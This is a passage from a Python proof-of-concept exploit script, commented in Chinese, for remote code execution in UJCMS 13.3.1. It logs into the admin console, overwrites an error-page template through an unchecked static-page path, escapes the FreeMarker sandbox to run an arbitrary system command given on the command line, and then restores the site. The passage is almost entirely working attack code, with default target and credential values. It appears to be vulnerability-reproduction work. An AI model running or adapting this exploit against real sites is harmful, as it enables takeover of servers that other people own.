                m = re.search(r'"position":\s*%d[^{}]*"name":\s*"([^"]*)"' % self.exec_pos, r.text)
                out = m.group(1) if m else ""
                return out.strip()
            time.sleep(1.5)
        raise PocError("匿名触发失败：HTTP %d，marker=%s，含残留指令=%s，未执行=%s。响应片段: %s"
                       % (last_status, self.marker in (last_text or ""),
                          "[#assign k=" in (last_text or ""), "${ox(q)}" in (last_text or ""),
                          (last_text or "")[:300].replace("\n", " ")))

    # ---------------- 恢复 ----------------
    def confirm_password(self):
        r = self.raw("GET", "/api/env/client-public-key")
        pub = r.text.strip()
        enc = sm2_encrypt(self.args.password.encode("utf-8"), pub)
        self.api("POST", "/api/auth/console/confirm", body={"password": enc})

    def put_template(self, file_id, name, text):
        body = {"id": file_id, "name": name, "text": text}
        try:
            self.api("PUT", "/api/backend/ext/web-file-template", body=body)
        except PocError as e:
            if e.status == 403:
                # 敏感操作需要再次验证口令（@RecentLogin）
                self.confirm_password()
                self.api("PUT", "/api/backend/ext/web-file-template", body=body)
            else:
                raise

    def restore(self):
        print("[*] 恢复现场...")
        problems = []
        # 1) 关闭静态化（避免删栏目再触发批量生成）
        try:
            cur = self.api("GET", "/api/backend/core/site-settings/html")
            disabled = {
                "enabled": False,
                "auto": bool(cur.get("auto", True)),
                "listPages": int(cur.get("listPages", 1)),
                "channel": cur.get("channel") or self.orig_html["channel"],
                "article": cur.get("article") or self.orig_html["article"],
            }
            self.api("PUT", "/api/backend/core/site-settings/html", body=disabled)
        except Exception as e:  # noqa: BLE001
            problems.append("关闭静态化失败: %s" % e)

        # 2) 删除临时栏目（连带删除其登记的静态文件：/themes/error/*.html 与被覆盖的模板文件）
        ids = []
        if self.chain_root_id:
            ids.append(self.chain_root_id)
        ids.extend(self.trigger_ids)
        if ids:
            try:
                self.api("DELETE", "/api/backend/core/channel", body=ids)
                print("  [+] 已删除临时栏目: %s" % ids)
            except Exception as e:  # noqa: BLE001
                problems.append("删除临时栏目失败(ids=%s): %s" % (ids, e))

        # 3) 恢复 templates/index.html
        if self.orig_tpl_text is not None:
            try:
                self.put_template(self.tpl_id, "index.html", self.orig_tpl_text)
                print("  [+] 已恢复 %s 原文" % self.tpl_id)
            except Exception as e:  # noqa: BLE001
                problems.append("恢复模板失败: %s" % e)

        # 4) 若 /themes/error/<500>.html 原本存在则写回
        if self.orig_err_text is not None:
            try:
                self.put_template("/error/%s.html" % self.leaf_slug, "%s.html" % self.leaf_slug, self.orig_err_text)
                print("  [+] 已恢复原 /themes/error/%s.html" % self.leaf_slug)
            except Exception as e:  # noqa: BLE001
                problems.append("恢复原错误页失败: %s" % e)

        # 5) 恢复原始静态化配置
        if self.orig_html:
            try:
                self.api("PUT", "/api/backend/core/site-settings/html", body=self.orig_html)
                print("  [+] 已恢复原始静态化配置: " + json.dumps(self.orig_html, ensure_ascii=False))
            except Exception as e:  # noqa: BLE001
                problems.append("恢复静态化配置失败: %s" % e)

        # 6) 原本开启静态化时重建全站静态页
        if self.orig_html and self.orig_html.get("enabled"):
            try:
                before = self.max_task_id()
                self.api("POST", "/api/backend/core/generator/html-all")
                tasks = self.wait_tasks(before, timeout=240, label=" (恢复后重建全站静态页)")
                errs = [t for t in tasks if t.get("status") == 2]
                if errs:
                    problems.append("重建全站静态页任务出错: " + (errs[0].get("errorInfo") or "")[:300])
                else:
                    print("  [+] 已触发全站静态页重建")
            except Exception as e:  # noqa: BLE001
                problems.append("重建全站静态页失败: %s" % e)

        if problems:
            print("  [!] 恢复过程中有问题(需人工检查):")
            for p in problems:
                print("      - " + p)
            print("  [!] 备份文件保留: %s" % os.path.abspath(self.args.backup_file))
            return False
        # 全量恢复成功：删除备份文件
        try:
            if os.path.exists(self.args.backup_file):
                os.remove(self.args.backup_file)
        except OSError:
            pass
        print("  [+] 现场已恢复，备份文件已删除")
        return True

    # ---------------- 主流程 ----------------
    def run(self):
        print("=" * 78)
        print("UJCMS 13.3.1 一键 RCE 复现 (静态页路径 -> 覆盖错误页模板 -> FreeMarker 逃逸)")
        print("目标: %s  账号: %s  命令: %r" % (self.base, self.args.user, self.args.cmd))
        print("片段(%d 个):" % len(self.frags))
        for i, f in enumerate(self.frags):
            print("  %02d [%2d] %s" % (i + 1, len(f), f))
        print("=" * 78)

        print("[*] 登录控制台（SM2 加密口令）...")
        self.login()
        print("  [+] 登录成功，站点上下文就绪")

        self.bootstrap()
        self.plant_error_template()
        out = self.trigger()
        return out


def _run_main(poc, args):
    exit_code = 0
    output = None
    try:
        output = poc.run()
    except PocError as e:
        poc.error = str(e)
        output = None
        exit_code = 1
    except KeyboardInterrupt:
        poc.error = "用户中断"
        output = None
        exit_code = 130

    if poc.mutated:
        if not args.no_restore:
            ok = poc.restore()
            if not ok and exit_code == 0:
                exit_code = 3
        else:
            print("[!] --no-restore 已指定，未恢复现场。")
            print("    原静态化配置: " + json.dumps(poc.orig_html, ensure_ascii=False))
            print("    原模板备份: %s" % os.path.abspath(args.backup_file))
            print("    也可手工用备份文件里的 orig_template_text 覆盖 %s 后恢复配置。" % poc.tpl_id)

    # 退出登录，结束本脚本创建的控制台会话（失败不影响结果）
    try:
        poc.api("POST", "/api/auth/console/logout", body={})
    except Exception:  # noqa: BLE001
        pass

    print("=" * 78)
    if exit_code == 0:
        print("[SUCCESS] RCE 验证成功！")
        print("  漏洞: 站点级静态页路径缺少保留目录校验 -> 覆盖 themes/error/%s.html 错误页模板" % poc.leaf_slug)
        print("        -> 匿名错误分派经 .data_model[请求属性] 逃逸 FreeMarker 沙箱 -> Runtime.exec")
        print("  执行命令: %s" % args.cmd)
        print("  命令输出: %r" % output)
        if args.no_restore:
            print("  [!] 现场未恢复 (--no-restore)：模板 %s 仍是被污染内容" % poc.tpl_id)
    else:
        print("[FAIL] 复现失败: %s" % poc.error)
    print("=" * 78)
    return exit_code, output


def main():
    ap = argparse.ArgumentParser(description="UJCMS 13.3.1 一键 RCE 复现脚本")
    ap.add_argument("--url", default="http://192.168.21.12:18088", help="目标地址，默认 http://192.168.21.12:18088")
    ap.add_argument("--user", default="admin", help="控制台用户名，默认 admin")
    ap.add_argument("--password", default="Ujcms@2026", help="控制台口令，默认 Ujcms@2026")
    ap.add_argument("--cmd", default="whoami", help="要执行的系统命令（默认 whoami，Linux/Windows 都可用；如 id / hostname）")
    ap.add_argument("--no-restore", action="store_true", help="验证后不自动恢复现场（模板保持被覆盖状态）")
    ap.add_argument("--force", action="store_true", help="忽略植入页含预期外 FreeMarker 语法时的保护性中止")
    ap.add_argument("--backup-file", default="ujcms_poc_backup.json", help="恢复用备份文件名")
    ap.add_argument("--verbose", action="store_true", help="打印完整的步骤日志（默认只打印最终结果）")
    args = ap.parse_args()

    try:
        poc = Poc(args)
    except ValueError as e:
        print("[FAIL] 参数错误: %s" % e)
        return 2

    if not args.verbose:
        import io as _io
        import contextlib
        buf = _io.StringIO()
        with contextlib.redirect_stdout(buf):
            exit_code, output = _run_main(poc, args)
        if exit_code == 0:
            print("[SUCCESS] RCE 成功 | 命令: %s | 输出: %s"
                  % (args.cmd, output if output not in (None, "") else "(无输出)"))
            if args.no_restore:
                print("[!] 现场未恢复 (--no-restore)")
        elif exit_code == 3:
            print("[FAIL] RCE 成功，但恢复现场失败: %s" % (poc.error or "见 --verbose"))
        else:
            print("[FAIL] RCE 失败: %s" % (poc.error or "unknown"))
        return exit_code

    return _run_main(poc, args)[0]


if __name__ == "__main__":
    sys.exit(main())
